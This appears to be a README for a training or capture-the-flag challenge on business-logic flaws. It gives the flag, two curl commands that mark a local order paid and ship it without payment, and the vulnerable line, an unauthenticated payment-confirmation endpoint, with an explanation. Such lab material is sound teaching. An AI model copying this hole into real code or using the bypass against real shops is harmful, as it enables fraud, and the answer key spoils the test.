# Workflow/State Machine Bypass — Hard

**Category:** 08-business-logic
**Flag:** `FLAG{workflow_bypass_hard_ok}`

## Objective

Shipping genuinely requires `status === 'paid'` now. Check how an
order gets marked paid in the first place.

## Run

```bash
./run.sh   # port 16303
```

## Curl

```bash
curl -s -X POST http://localhost:16303/api/orders/1/confirm-payment \
  -H 'Content-Type: application/json' -d '{"confirmed":true}'
curl -s -X POST http://localhost:16303/api/orders/1/ship
```

## The Bug

```js
if ((req.body && req.body.confirmed) === true) order.status = 'paid';   // 🚨 trusts the caller directly
```

`confirm-payment` is meant to be called by a trusted payment
processor's webhook after a real charge clears — with a signature or
some other proof it actually came from the processor. As written, it's
just an ordinary endpoint that believes whatever the client tells it.
The "paid" check downstream is airtight; what feeds it isn't.
